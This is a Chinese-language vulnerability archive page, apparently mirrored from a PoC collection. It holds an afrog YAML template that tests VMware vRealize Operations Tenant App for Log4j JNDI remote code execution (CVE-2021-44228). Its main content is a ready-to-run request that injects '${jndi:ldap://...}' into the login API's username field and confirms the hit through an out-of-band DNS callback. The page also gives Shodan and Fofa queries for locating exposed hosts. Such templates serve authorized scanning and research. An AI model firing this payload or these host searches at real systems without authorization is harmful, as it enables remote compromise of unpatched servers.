---
title: 'vrealize-operations-log4j-rce: VMware vRealize Operations Tenant App Log4j JNDI Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: vrealize operations
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vrealize-operations-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/KayJASgIBUwFf2zxT-uARFpgnobteJgjHl52R8mvzVbsD6mOvfotJBaJDl5HM3IydL6l2IQhgU7aJeYvR5cdzw3JSQsxA1udQnX653LsdwnMrfm2AkLBGWSSXQt2WDfJN7am5ap0xI9XGmYVF9s
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vrealize-operations-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/vmware-vrealize-operations-tenant-jndi-remote-code-execution-apache-log4j_22833
- https://knowledge.broadcom.com/external/article?legacyId=87076
- https://www.tenable.com/plugins/nessus/156932
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://techietech.org/patching-vmware-vrealize-operations-for-log4j-vulnerability-cve-2021-44228-cve-2021-45046/
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
---

# vrealize-operations-log4j-rce: VMware vRealize Operations Tenant App Log4j JNDI Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KayJASgIBUwFf2zxT-uARFpgnobteJgjHl52R8mvzVbsD6mOvfotJBaJDl5HM3IydL6l2IQhgU7aJeYvR5cdzw3JSQsxA1udQnX653LsdwnMrfm2AkLBGWSSXQt2WDfJN7am5ap0xI9XGmYVF9s) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：vrealize operations
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMware vRealize Operations is susceptible to a critical vulnerability in Apache Log4j which may allow remote code execution in an impacted vRealize Operations Tenant application.Shodan: http.title:"vRealize Operations Tenant App"Fofa: title="vRealize Operations Tenant App"

## PoC

```yaml
id: vrealize-operations-log4j-rce

info:
  name: VMware vRealize Operations Tenant App Log4j JNDI Remote Code Execution
  author: bughuntersurya, NLEG
  severity: critical
  verified: true
  description: |
    VMware vRealize Operations is susceptible to a critical vulnerability in Apache Log4j which may allow remote code execution in an impacted vRealize Operations Tenant application.
    Shodan: http.title:"vRealize Operations Tenant App"
    Fofa: title="vRealize Operations Tenant App"
  reference:
    - https://www.vmware.com/security/advisories/VMSA-2021-0028.html
    - https://core.vmware.com/vmsa-2021-0028-questions-answers-faq
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
    - https://nvd.nist.gov/vuln/detail/CVE-2021-45046
  tags: vmware,log4j,rce,jndi
  created: 2023/07/02

set:
  rooturl: request.url
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: POST
      path: /suite-api/api/auth/token/acquire
      headers:
        Content-Type: application/json
        Origin: "{{rooturl}}"
        Referer: "{{rooturl}}/ui/"
      body: |
        {"username":"${jndi:ldap://{{oobDNS}}}","password":"admin"}
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_vrealize-operations-log4j-rce-vmware-vrealize-operations-tenant-app-log4j-jndi-remote-code.yaml`](../../pocs/2025/2025_vrealize-operations-log4j-rce-vmware-vrealize-operations-tenant-app-log4j-jndi-remote-code.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/vrealize-operations-log4j-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vrealize-operations-log4j-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/vmware-vrealize-operations-tenant-jndi-remote-code-execution-apache-log4j_22833
- https://knowledge.broadcom.com/external/article?legacyId=87076
- https://www.tenable.com/plugins/nessus/156932
- https://www.vmware.com/security/advisories/VMSA-2021-0028.html
- https://techietech.org/patching-vmware-vrealize-operations-for-log4j-vulnerability-cve-2021-44228-cve-2021-45046/
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
